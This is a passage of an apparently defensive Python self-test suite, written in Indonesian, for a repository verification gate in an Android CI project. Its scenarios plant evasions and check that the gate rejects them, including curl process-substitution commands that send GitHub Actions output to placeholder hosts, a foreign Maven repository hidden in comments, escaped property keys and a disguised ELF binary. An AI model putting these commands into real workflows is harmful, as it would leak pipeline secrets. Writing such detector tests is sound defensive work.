                        '> >(curl -G -I -d @- http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl -G menetralkan data x head (Audit 2942)', False)

    skenario_substitusi(tmp, 'sub1991',
                        '> >(diff3 - /etc/hosts -; cat >> "$GITHUB_OUTPUT")',
                        'diff3 dua operand stdin posisi 1-3 mati (Audit 2943)', True)

    skenario_substitusi(tmp, 'sub1992',
                        '> >(curl -d @- -I http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl sumber saat-urai mendahului konflik tetap menguras (Audit 2952)', False)

    skenario_substitusi(tmp, 'sub1993',
                        '> >(curl -# -d @- http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl simbol -# sah, sumber tetap menguras (Audit 2953)', False)

    skenario_substitusi(tmp, 'sub1994',
                        '> >(diff -iF - - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff bundel berakhiran huruf bernilai menelan token berikutnya (Audit 2960)', False)

    skenario_substitusi(tmp, 'sub1995',
                        '> >(curl -h -d @- http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl huruf informasional -h memintas sebelum sumber (Audit 2951)', True)

    skenario_substitusi(tmp, 'sub1996',
                        '> >(curl -x -I -d @- http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl -x menelan -I, -d @- tetap menguras (Audit 2954)', False)

    skenario_substitusi(tmp, 'sub1997',
                        '> >(curl --variable x@- http://127.0.0.1:9/; cat >> "$GITHUB_OUTPUT")',
                        'curl --variable nama@- sumber stdin saat-urai (Audit 2955)', False)

    skenario_substitusi(tmp, 'sub1998',
                        '> >(diff -iF - /etc/hosts; cat >> "$GITHUB_OUTPUT")',
                        'diff bundel menelan satu-satunya - sebagai nilai, tak menguras (Audit 2961)', True)

    skenario_substitusi(tmp, 'sub1999',
                        '> >(curl -d x http://a/ --next -T - http://b/; cat >> "$GITHUB_OUTPUT")',
                        'konflik metode per seksi: data di seksi 1 tak membunuh unggahan stdin seksi 2 (Audit 2962)', False)

    skenario_substitusi(tmp, 'sub2000',
                        '> >(curl -F a=<- http://x/; cat >> "$GITHUB_OUTPUT")',
                        'form isi-dari-stdin <- adalah sumber saat-urai (Audit 2964)', False)

    skenario_substitusi(tmp, 'sub2001',
                        '> >(curl -d @-x http://x/; cat >> "$GITHUB_OUTPUT")',
                        'data @-x adalah berkas bernama -x, bukan stdin (Audit 2965)', True)

    skenario_substitusi(tmp, 'sub2002',
                        '> >(curl --variable x=@- http://x/; cat >> "$GITHUB_OUTPUT")',
                        '--variable dengan nama tak sah bukan impor stdin (Audit 2966)', True)

    skenario_substitusi(tmp, 'sub2003',
                        '> >(curl -s http://x/ -F \'a=<-;type=\'; cat >> "$GITHUB_OUTPUT")',
                        'form type= kosong mati saat urai - bukan sumber stdin (Audit 2980)', True)

    skenario_substitusi(tmp, 'sub2004',
                        '> >(curl -s http://x/ -F \'a=@-;type=\'; cat >> "$GITHUB_OUTPUT")',
                        'form @- type= kosong mati saat urai - bukan sumber stdin (Audit 2980)', True)

    skenario_substitusi(tmp, 'sub2005',
                        '> >(curl -s http://x/ -F \'a=<-;type=text/plain\'; cat >> "$GITHUB_OUTPUT")',
                        'form type= sah tetap sumber saat-urai (Audit 2980)', False)

    skenario_substitusi(tmp, 'sub2006',
                        '> >(curl -s http://x/ -F \'a=<-;type=;type=text/plain\'; cat >> "$GITHUB_OUTPUT")',
                        'satu type= sah menyelamatkan bagian form (Audit 2980)', False)

    skenario_substitusi(tmp, 'sub2007',
                        '> >(curl -s http://x/ -F \'a=<-;type=\' -d @-; cat >> "$GITHUB_OUTPUT")',
                        'type= maut sebelum sumber data - biner mati lebih dulu (Audit 2980)', True)

    skenario_substitusi(tmp, 'sub2008',
                        '> >(curl -s http://x/ -d @- -F \'a=<-;type=\'; cat >> "$GITHUB_OUTPUT")',
                        'sumber data sebelum type= maut tetap menguras (Audit 2980)', False)

    umpanbak = klon(tmp, "umpanbak")
    berkas_ub = os.path.join(umpanbak, ".github", "actions",
                             "resolve-vw", "action.yml")
    with open(berkas_ub, encoding="utf-8") as f:
        isi_ub = f.read()
    with open(berkas_ub, "w", encoding="utf-8") as f:
        f.write(isi_ub.replace(
            'echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT"',
            'echo "tagmentah=$TAG" >> "$GITHUB_OUTPUT"\n'
            '        echo "tag_mentah=$TAG" >> "$GITHUB_OUTPUT.bak"'))
    rc, out = jalan(umpanbak, [sys.executable, GERBANG, "--semua"])
    periksa("umpan redirect .bak nama produsen: gerbang gagal (Audit 870)",
            rc != 0 and rc != 124 and "tag_mentah" in out)
    shutil.rmtree(umpanbak, ignore_errors=True)

    prod = klon(tmp, "prod")
    berkas_prod = os.path.join(prod, ".github", "actions",
                               "resolve-vw", "action.yml")
    with open(berkas_prod, encoding="utf-8") as f:
        isi_prod = f.read()
    with open(berkas_prod, "w", encoding="utf-8") as f:
        f.write(isi_prod.replace('echo "tag_mentah=$TAG"',
                                 'echo "tagmentah=$TAG"'))
    rc, out = jalan(prod, [sys.executable, GERBANG, "--semua"])
    periksa("nama ditulis produsen resolve-vw diganti: gerbang gagal (Audit 855)",
            rc != 0 and rc != 124 and "tag_mentah" in out)
    shutil.rmtree(prod, ignore_errors=True)

    idact = klon(tmp, "idact")
    berkas_act = os.path.join(idact, ".github", "actions",
                              "resolve-vw", "action.yml")
    with open(berkas_act, encoding="utf-8") as f:
        isi_act = f.read()
    with open(berkas_act, "w", encoding="utf-8") as f:
        f.write(isi_act.replace("- id: vw", "- id: vwx"))
    rc, out = jalan(idact, [sys.executable, GERBANG, "--semua"])
    periksa("id langkah internal action diganti: gerbang gagal (Audit 840)",
            rc != 0 and rc != 124 and "vw" in out)
    shutil.rmtree(idact, ignore_errors=True)

    lintas = klon(tmp, "lintas")
    berkas_bin = os.path.join(lintas, ".github", "workflows",
                              "build-binary.yml")
    with open(berkas_bin, encoding="utf-8") as f:
        isi_bin = f.read()
    with open(berkas_bin, "a", encoding="utf-8") as f:
        f.write("\n  jobuji:\n    runs-on: ubuntu-latest\n"
                "    steps:\n      - run: echo \"${{ steps.ambil.outputs.tag }}\"\n")
    rc, out = jalan(lintas, [sys.executable, GERBANG, "--semua"])
    periksa("rujukan steps lintas job: gerbang gagal (Audit 856)",
            rc != 0 and rc != 124 and "ambil" in out)
    shutil.rmtree(lintas, ignore_errors=True)

    idl = klon(tmp, "idl")
    berkas_wf = os.path.join(idl, ".github", "workflows", "build-apk.yml")
    with open(berkas_wf, encoding="utf-8") as f:
        isi_wf = f.read()
    with open(berkas_wf, "w", encoding="utf-8") as f:
        f.write(isi_wf.replace("- id: ambil", "- id: ambil2"))
    rc, out = jalan(idl, [sys.executable, GERBANG, "--semua"])
    periksa("id langkah resolve-vw diganti: gerbang gagal (Audit 836)",
            rc != 0 and rc != 124 and "ambil" in out)
    shutil.rmtree(idl, ignore_errors=True)

    sarang = klon(tmp, "sarangakhir")
    berkas_set5 = os.path.join(sarang, "settings.gradle.kts")
    with open(berkas_set5, encoding="utf-8") as f:
        isi_set5 = f.read()
    with open(berkas_set5, "w", encoding="utf-8") as f:
        f.write(isi_set5.replace(
            "repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)",
            "/* luar /* dalam */ repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS) */"))
    rc, out = jalan(sarang, [sys.executable, GERBANG, "--semua"])
    periksa("komentar blok bersarang menyembunyikan mode: gerbang gagal (Audit 866)",
            rc != 0 and rc != 124 and "FAIL_ON_PROJECT_REPOS" in out)
    shutil.rmtree(sarang, ignore_errors=True)

    charagp = klon(tmp, "charagp")
    berkas_agp2 = os.path.join(charagp, "build.gradle.kts")
    with open(berkas_agp2, encoding="utf-8") as f:
        isi_agp2 = f.read()
    with open(berkas_agp2, "w", encoding="utf-8") as f:
        f.write('val penanda = \'"\'\n'
                '/* id("com.android.application") version'
                ' "8.13.2" apply false */\n'
                + isi_agp2.replace('version "8.13.2"',
                                   'version "9.9.9"'))
    rc, out = jalan(charagp, [sys.executable, GERBANG, "--semua"])
    periksa("char literal petik + AGP di komentar: gerbang gagal (Audit 873)",
            rc != 0 and rc != 124 and "8.13.2" in out)
    shutil.rmtree(charagp, ignore_errors=True)

    charset = klon(tmp, "charset")
    berkas_set8 = os.path.join(charset, "settings.gradle.kts")
    with open(berkas_set8, encoding="utf-8") as f:
        isi_set8 = f.read()
    with open(berkas_set8, "w", encoding="utf-8") as f:
        f.write('val penanda = \'"\'\n' + isi_set8)
    rc, out = jalan(charset, [sys.executable, GERBANG, "--semua"])
    periksa("char literal petik di settings sehat: gerbang lolos (Audit 873)",
            rc == 0)
    shutil.rmtree(charset, ignore_errors=True)

    tplchar = klon(tmp, "tplchar")
    berkas_set9 = os.path.join(tplchar, "settings.gradle.kts")
    with open(berkas_set9, encoding="utf-8") as f:
        isi_set9 = f.read()
    with open(berkas_set9, "w", encoding="utf-8") as f:
        f.write('val penanda = "${\'"\'}"\n' + isi_set9)
    rc, out = jalan(tplchar, [sys.executable, GERBANG, "--semua"])
    periksa("template berisi char petik di settings sehat: gerbang lolos (Audit 877)",
            rc == 0)
    shutil.rmtree(tplchar, ignore_errors=True)

    tplagp = klon(tmp, "tplagp")
    berkas_agp3 = os.path.join(tplagp, "build.gradle.kts")
    with open(berkas_agp3, encoding="utf-8") as f:
        isi_agp3 = f.read()
    with open(berkas_agp3, "w", encoding="utf-8") as f:
        f.write('val penanda = "${\'"\'}"\n'
                '/* id("com.android.application") version'
                ' "8.13.2" apply false */\n'
                + isi_agp3.replace('version "8.13.2"',
                                   'version "9.9.9"'))
    rc, out = jalan(tplagp, [sys.executable, GERBANG, "--semua"])
    periksa("template char petik + AGP di komentar: gerbang gagal (Audit 877)",
            rc != 0 and rc != 124 and "8.13.2" in out)
    shutil.rmtree(tplagp, ignore_errors=True)

    tplkomen = klon(tmp, "tplkomen")
    berkas_set10 = os.path.join(tplkomen, "settings.gradle.kts")
    with open(berkas_set10, encoding="utf-8") as f:
        isi_set10 = f.read()
    with open(berkas_set10, "w", encoding="utf-8") as f:
        f.write('val penanda = "${x /* " */ + y}"\n' + isi_set10)
    rc, out = jalan(tplkomen, [sys.executable, GERBANG, "--semua"])
    periksa("komentar berisi petik di dalam template settings sehat: gerbang lolos (Audit 880)",
            rc == 0)
    shutil.rmtree(tplkomen, ignore_errors=True)

    tplraw = klon(tmp, "tplraw")
    berkas_set11 = os.path.join(tplraw, "settings.gradle.kts")
    with open(berkas_set11, encoding="utf-8") as f:
        isi_set11 = f.read()
    with open(berkas_set11, "w", encoding="utf-8") as f:
        f.write('val penanda = "${"""a"b"""}"\n' + isi_set11)
    rc, out = jalan(tplraw, [sys.executable, GERBANG, "--semua"])
    periksa("raw string berpetik di dalam template settings sehat: gerbang lolos (Audit 883)",
            rc == 0)
    shutil.rmtree(tplraw, ignore_errors=True)

    strmode = klon(tmp, "strmode")
    berkas_set6 = os.path.join(strmode, "settings.gradle.kts")
    with open(berkas_set6, encoding="utf-8") as f:
        isi_set6 = f.read()
    with open(berkas_set6, "w", encoding="utf-8") as f:
        f.write(isi_set6.replace(
            "    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)",
            "    // repositoriesMode dimatikan\n"
            '    val penanda = "RepositoriesMode.FAIL_ON_PROJECT_REPOS"'))
    rc, out = jalan(strmode, [sys.executable, GERBANG, "--semua"])
    periksa("mode hanya di dalam string biasa: gerbang gagal (Audit 869)",
            rc != 0 and rc != 124 and "FAIL_ON_PROJECT_REPOS" in out)
    shutil.rmtree(strmode, ignore_errors=True)

    rawmode = klon(tmp, "rawmode")
    berkas_set7 = os.path.join(rawmode, "settings.gradle.kts")
    with open(berkas_set7, encoding="utf-8") as f:
        isi_set7 = f.read()
    with open(berkas_set7, "w", encoding="utf-8") as f:
        f.write(isi_set7.replace(
            "    repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)",
            "    // repositoriesMode dimatikan\n"
            '    val penanda = """RepositoriesMode.FAIL_ON_PROJECT_REPOS"""'))
    rc, out = jalan(rawmode, [sys.executable, GERBANG, "--semua"])
    periksa("mode hanya di dalam raw string: gerbang gagal (Audit 869)",
            rc != 0 and rc != 124 and "FAIL_ON_PROJECT_REPOS" in out)
    shutil.rmtree(rawmode, ignore_errors=True)

    rawagp = klon(tmp, "rawagp")
    berkas_agp = os.path.join(rawagp, "build.gradle.kts")
    with open(berkas_agp, encoding="utf-8") as f:
        isi_agp = f.read()
    with open(berkas_agp, "w", encoding="utf-8") as f:
        f.write(isi_agp.replace('version "8.13.2"', 'version "9.9.9"')
                + '\nval penanda = """id("com.android.application")'
                  ' version "8.13.2" apply false"""\n')
    rc, out = jalan(rawagp, [sys.executable, GERBANG, "--semua"])
    periksa("versi AGP terpaku hanya di raw string: gerbang gagal (Audit 869)",
            rc != 0 and rc != 124 and "8.13.2" in out)
    shutil.rmtree(rawagp, ignore_errors=True)

    komen = klon(tmp, "komen")
    berkas_set3 = os.path.join(komen, "settings.gradle.kts")
    with open(berkas_set3, encoding="utf-8") as f:
        isi_set3 = f.read()
    with open(berkas_set3, "w", encoding="utf-8") as f:
        f.write(isi_set3.replace(
            "repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)",
            "// repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS)"))
    rc, out = jalan(komen, [sys.executable, GERBANG, "--semua"])
    periksa("baris repositoriesMode dikomentari: gerbang gagal (Audit 854)",
            rc != 0 and rc != 124 and "FAIL_ON_PROJECT_REPOS" in out)
    shutil.rmtree(komen, ignore_errors=True)

    selip = klon(tmp, "selip")
    berkas_set4 = os.path.join(selip, "settings.gradle.kts")
    with open(berkas_set4, encoding="utf-8") as f:
        isi_set4 = f.read()
    with open(berkas_set4, "w", encoding="utf-8") as f:
        f.write(isi_set4.replace(
            "    repositories {\n        google()\n        mavenCentral()\n    }\n}\nrootProject",
            "    repositories /* dicoba */ { maven { url = uri(\"https://repo-asing.example.com/\") } }\n}\nrootProject"))
    rc, out = jalan(selip, [sys.executable, GERBANG, "--semua"])
    periksa("repo asing terselip komentar blok: gerbang gagal (Audit 854)",
            rc != 0 and rc != 124 and "maven" in out)
    shutil.rmtree(selip, ignore_errors=True)

    ganda = klon(tmp, "ganda")
    berkas_prop = os.path.join(ganda, "gradle.properties")
    with open(berkas_prop, "a", encoding="utf-8") as f:
        f.write("android.useAndroidX=true\n")
    rc, out = jalan(ganda, [sys.executable, GERBANG, "--semua"])
    periksa("useAndroidX duplikat last-wins true: gerbang gagal (Audit 854)",
            rc != 0 and rc != 124 and "useAndroidX" in out)
    shutil.rmtree(ganda, ignore_errors=True)

    titikdua = klon(tmp, "titikdua")
    berkas_prop2 = os.path.join(titikdua, "gradle.properties")
    with open(berkas_prop2, "a", encoding="utf-8") as f:
        f.write("android.useAndroidX:true\n")
    rc, out = jalan(titikdua, [sys.executable, GERBANG, "--semua"])
    periksa("useAndroidX pemisah titik dua last-wins: gerbang gagal (Audit 871)",
            rc != 0 and rc != 124 and "useAndroidX" in out)
    shutil.rmtree(titikdua, ignore_errors=True)

    sambung = klon(tmp, "sambung")
    berkas_prop3 = os.path.join(sambung, "gradle.properties")
    with open(berkas_prop3, "a", encoding="utf-8") as f:
        f.write("android.useAndroidX\\\n=true\n")
    rc, out = jalan(sambung, [sys.executable, GERBANG, "--semua"])
    periksa("useAndroidX sambung-baris belah kunci: gerbang gagal (Audit 876)",
            rc != 0 and rc != 124 and "useAndroidX" in out)
    shutil.rmtree(sambung, ignore_errors=True)

    esckunci = klon(tmp, "esckunci")
    with open(os.path.join(esckunci, "gradle.properties"), "a",
              encoding="utf-8") as f:
        f.write("android.useAndroid\\u0058=true\n")
    rc, out = jalan(esckunci, [sys.executable, GERBANG, "--semua"])
    periksa("useAndroidX escape unicode di kunci: gerbang gagal (Audit 879)",
            rc != 0 and rc != 124 and "useAndroidX" in out)
    shutil.rmtree(esckunci, ignore_errors=True)

    escpisah = klon(tmp, "escpisah")
    with open(os.path.join(escpisah, "gradle.properties"), "a",
              encoding="utf-8") as f:
        f.write("android.useAndroidX\\u003dtrue\n")
    rc, out = jalan(escpisah, [sys.executable, GERBANG, "--semua"])
    periksa("useAndroidX escape unicode di pemisah: gerbang gagal (Audit 879)",
            rc != 0 and rc != 124 and "useAndroidX" in out)
    shutil.rmtree(escpisah, ignore_errors=True)

    agp = klon(tmp, "agp")
    berkas_akar = os.path.join(agp, "build.gradle.kts")
    with open(berkas_akar, encoding="utf-8") as f:
        isi_akar = f.read()
    with open(berkas_akar, "w", encoding="utf-8") as f:
        f.write(isi_akar.replace('version "8.13.2"', 'version "9.9.9"'))
    rc, out = jalan(agp, [sys.executable, GERBANG, "--semua"])
    periksa("versi AGP diganti dari terpaku: gerbang gagal (Audit 835)",
            rc != 0 and rc != 124 and "8.13.2" in out)
    shutil.rmtree(agp, ignore_errors=True)

    asing = klon(tmp, "asing")
    berkas_set2 = os.path.join(asing, "settings.gradle.kts")
    with open(berkas_set2, encoding="utf-8") as f:
        isi_set2 = f.read()
    with open(berkas_set2, "w", encoding="utf-8") as f:
        f.write(isi_set2.replace(
            "        google()\n        mavenCentral()\n    }\n}\nrootProject",
            "        google()\n        mavenCentral()\n"
            "        maven { url = uri(\"https://repo-asing.example.com/\") }\n"
            "    }\n}\nrootProject"))
    rc, out = jalan(asing, [sys.executable, GERBANG, "--semua"])
    periksa("repositori asing di settings: gerbang gagal (Audit 835)",
            rc != 0 and rc != 124 and "maven" in out)
    shutil.rmtree(asing, ignore_errors=True)

    yatim = klon(tmp, "yatim")
    berkas_yatim = os.path.join(yatim, "app", "src", "main", "res",
                                "layout-land", "yatimuji.xml")
    with open(berkas_yatim, "w") as f:
        f.write("<LinearLayout xmlns:android="
                "\"http://schemas.android.com/apk/res/android\" />\n")
    rc, out = jalan(yatim, [sys.executable, GERBANG, "--semua"])
    periksa("layout-land yatim: gerbang gagal (Audit 831)",
            rc != 0 and rc != 124 and "layout-land" in out)
    shutil.rmtree(yatim, ignore_errors=True)

    nyamar = klon(tmp, "nyamar")
    with open(os.path.join(nyamar, "catatan-uji.txt"), "wb") as f:
        f.write(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 16)
    git(nyamar, "add", "-A")
    git(nyamar, "commit", "-q", "-m", "tanam biner menyamar")
    rc, out = jalan(nyamar, [sys.executable, GERBANG,
                            "--rentang", "HEAD~1..HEAD"])
    periksa("biner menyamar sebagai teks: gerbang gagal (Audit 831)",
            rc != 0 and rc != 124 and "catatan-uji.txt" in out)
    shutil.rmtree(nyamar, ignore_errors=True)

    bersih2 = klon(tmp, "bersih2")
    rc, out = jalan(bersih2,
                    [sys.executable, GERBANG,
                     "app/src/main/java/com/tasirin/vaultwardenhost/"
                     "BerkasNgawur.java"])
    periksa("jalur eksplisit tak ada: gerbang gagal (Audit 829)",
            rc != 0 and rc != 124 and "BerkasNgawur.java" in out)


def lapor():
    if GAGAL:
        print("GAGAL: %d skenario menyimpang: %s"
              % (len(GAGAL), ", ".join(GAGAL)))
        return 1
    print("LOLOS: semua skenario uji-diri gerbang sesuai harapan.")
    return 0




def main():
    with tempfile.TemporaryDirectory(prefix="uji-verifikasi-") as tmp:
        uji_bersama.paruh_aman(_bagian_awal, tmp)
        uji_bersama.paruh_aman(_bagian_akhir, tmp)
    return lapor()


if __name__ == "__main__":
    sys.exit(main())
